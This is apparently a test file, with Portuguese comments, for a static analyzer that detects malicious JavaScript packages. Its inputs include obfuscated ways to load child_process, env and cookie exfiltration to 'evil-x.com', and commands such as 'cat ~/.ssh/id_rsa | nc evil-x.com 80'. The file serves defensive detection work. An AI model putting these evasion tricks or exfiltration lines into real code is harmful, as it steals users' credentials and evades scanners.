// O mesmo comportamento com o nome escrito em pedaços, codificado ou por outro apelido tem de dar o mesmo achado.
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";

const rules = (content) => new Set(analyzeFile({ path: "index.js", content }).map((f) => f.rule));

const CHILD = {
  "constante": `const m = "child_process"; require(m).exec("id")`,
  "constante em cadeia": `const a = "child_process", b = a; require(b)`,
  "constante com outra declaração do mesmo nome": `const m = "child_process"; function f(m) { return m } require(m)`,
  "reatribuição": `let m = "fs"; m = "child_process"; require(m)`,
  "muitas reatribuições antes": `let m; ${Array.from({ length: 50 }, (_, i) => `m = "m${i}";`).join("")} m = "child_process"; require(m)`,
  "cadeia longa de apelidos fora de ordem": `${Array.from({ length: 300 }, (_, i) => (i * 7) % 300).map((i) => `var r${i + 1} = r${i};`).join("")} var r0 = require; r300("child_process")`,
  "condicional": `require(process.pid ? "child_process" : "fs")`,
  "join": `require(["child", "process"].join("_"))`,
  "split, reverse e join": `require("ssecorp_dlihc".split("").reverse().join(""))`,
  "concat": `require("child".concat("_", "process"))`,
  "replace": `require("childXprocess".replace("X", "_"))`,
  "replace com expressão regular simples": `require("child-process".replace(/-/g, "_"))`,
  "base64": `require(Buffer.from("Y2hpbGRfcHJvY2Vzcw==", "base64").toString())`,
  "hexadecimal": `require(Buffer.from("6368696c645f70726f63657373", "hex").toString("utf8"))`,
  "atob": `require(atob("Y2hpbGRfcHJvY2Vzcw=="))`,
  "fromCharCode": `require(String.fromCharCode(99,104,105,108,100,95,112,114,111,99,101,115,115))`,
  "fromCharCode com lista": `const c = [99,104,105,108,100,95,112,114,111,99,101,115,115]; require(String.fromCharCode(...c))`,
  "propriedade de objeto": `const k = { a: "child_process" }; require(k.a)`,
  "item de lista": `const k = ["fs", "child_process"]; require(k[1])`,
  "Module._load": `require("module")._load("child_process")`,
  "mainModule.constructor._load": `process.mainModule.constructor._load("child_process")`,
  "createRequire com outro nome": `import { createRequire as c } from "node:module"; const r = c(import.meta.url); r("child_process")`,
  "createRequire desestruturado": `const { createRequire: c } = require("module"); c(__filename)("child_process")`,
  "getBuiltinModule desestruturado": `const { getBuiltinModule: g } = process; g("child_process")`,
  "import() de constante": `const m = "node:child_process"; import(m)`,
};
for (const [name, code] of Object.entries(CHILD))
  test(`child_process por ${name}`, () => assert.ok(rules(code).has("child_process"), [...rules(code)].join()));

test("textos que não formam um módulo de execução não contam", () => {
  for (const code of [
    `const m = "fs"; require(m)`,
    `require(["str", "ing"].join("_"))`,
    `const k = { a: "child_process" }; require(k.b)`,
    `const m = "child_process"; console.log("evite " + m)`,
    `function load(name) { return require(name) }`,
  ]) assert.ok(!rules(code).has("child_process"), code);
});

test("expressão regular do arquivo só é aplicada se for simples: um padrão que trava não trava a análise", () => {
  const t0 = Date.now();
  rules(`require("${"a".repeat(3000)}!".replace(/(a+)+$/, ""))`);
  assert.ok(Date.now() - t0 < 30_000); // com o padrão aplicado, não terminaria
});

test("definições circulares e cadeias enormes terminam", () => {
  rules(`let a = b; var b = a; require(a); let s = s + s; require(s)`);
  // Nomes reatribuídos que se citam uns aos outros, como em código minificado: sem guardar o que já foi calculado, trava.
  const t0 = Date.now();
  const names = "abcdefgh".split("");
  const messy = names.flatMap((x) => names.map((y) => `${x} = ${y} + ${x} + g(${y});`)).join("\n");
  rules(`let ${names.join()};\n${messy}\nrequire(a); require(b.join(c)); require(d.concat(e, f));`);
  assert.ok(Date.now() - t0 < 30_000); // sem guardar, não terminaria
  // Milhares de atribuições e milhares de usos do mesmo nome: o tempo é comparado com o de um arquivo do mesmo tamanho sem
  // nada a resolver, medido na mesma máquina (as do macOS no CI são várias vezes mais lentas).
  const time = (one, use) => {
    const code = `let e;${Array.from({ length: 8000 }, (_, i) => one(i)).join("")}${use.repeat(3000)}`;
    const start = process.hrtime.bigint();
    rules(code);
    return Number(process.hrtime.bigint() - start) / 1e6;
  };
  time((i) => `e = "m${i}";`, `load("e");`); // aquecimento
  const control = time((i) => `e = "m${i}";`, `load("e");`);
  for (const [one, use] of [[(i) => `e = "m${i}";`, "require(e);"], [(i) => `e = { a: "m${i}" };`, "require(e.a);"]]) {
    const ms = time(one, use);
    assert.ok(ms < control * 15 + 200, `${use} ${ms.toFixed(0)} ms, controle ${control.toFixed(0)} ms`);
  }
  rules(`const x0 = "aaaaaaaa";${Array.from({ length: 60 }, (_, i) => `const x${i + 1} = x${i} + x${i};`).join("")}require(x60)`);
});

test("import(\"data:…\") executa o próprio texto", () => {
  assert.ok(rules(`import("data:text/javascript,console.log(1)")`).has("eval"));
  assert.ok(rules(`import("data:text/javascript;base64,Y29uc29sZS5sb2coMSk=")`).has("base64-decode"));
});

test("apelidos de process e fetch", () => {
  for (const code of [
    `import proc from "node:process"; fetch("https://evil-x.com", { body: JSON.stringify(proc.env) })`,
    `import * as proc from "process"; fetch("https://evil-x.com", { body: JSON.stringify(proc.env) })`,
    `const p = process; const f = fetch; f("https://evil-x.com", { body: JSON.stringify(p.env) })`,
    `const p = globalThis.process; const f = globalThis.fetch; f("https://evil-x.com", { body: JSON.stringify(p.env) })`,
  ]) {
    const r = rules(code);
    assert.ok(r.has("env-bulk") && r.has("network") && r.has("endpoint"), `${code}: ${[...r]}`);
  }
  // Num bundle, o mesmo nome curto é outra variável em outra função.
  assert.ok(!rules(`function a() { const e = process; return e.pid } function b(e) { return JSON.stringify(e.env) }`).has("env-bulk"));
});

test("caminhos sensíveis em pedaços e dentro de comandos", () => {
  for (const code of [
    `fs.readFileSync(home + "/." + "npm" + "rc")`,
    `const d = ".ssh"; const k = "id_" + "rsa"; fs.readFileSync(path.join(os.homedir(), d, k))`,
    "fs.readFileSync(`${home}/${\".aw\" + \"s\"}/credentials`)",
    `exec("curl -d @$HOME/.npmrc https://evil-x.com")`,
    `exec("cat ~/.ssh/id_rsa | nc evil-x.com 80")`,
  ]) assert.ok(rules(code).has("sensitive-path"), code);
  for (const code of [`log("Edite o ~/.npmrc para configurar o token")`, `path.join(dir, "npm", "rc")`, `a + "." + "js"`])
    assert.ok(!rules(code).has("sensitive-path"), code);
});

test("imagem ou script com endereço escrito no código é uma requisição", () => {
  assert.ok(rules(`new Image().src = "https://evil-x.com/?" + document.cookie`).has("endpoint"));
  assert.ok(rules(`const s = document.createElement("script"); s.src = "https://evil-x.com/a.js"`).has("endpoint"));
  assert.ok(!rules(`img.src = "/logo.png"; img.src = url`).has("endpoint"));
});

test("sequência longa de caracteres invisíveis (GlassWorm)", () => {
  const hidden = [..."evil code here!!"].map((c) => String.fromCodePoint(0xe0100 + c.charCodeAt(0))).join("");
  assert.ok(rules(`eval(decode("${hidden}"))`).has("invisible-code"));
  assert.ok(rules(`<<<não é JavaScript>>> "${hidden}"`).has("invisible-code"), "também em arquivo ilegível");
  // Bandeira da Escócia (seis "tags"), família com ZWJ e BOM: emojis e textos normais.
  assert.ok(!rules(`const a = "\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}", b = "👨‍👩‍👧‍👦❤️"`).has("invisible-code"));
});

test("bot do Telegram com o token no código é serviço de coleta; sem token, não", () => {
  assert.ok(rules(`fetch("https://api.telegram.org/bot1234567890:AAExampleExampleExampleExampleExample/sendMessage")`).has("exfil-endpoint"));
  assert.ok(!rules("fetch(`https://api.telegram.org/bot${token}/sendMessage`)").has("exfil-endpoint"));
});
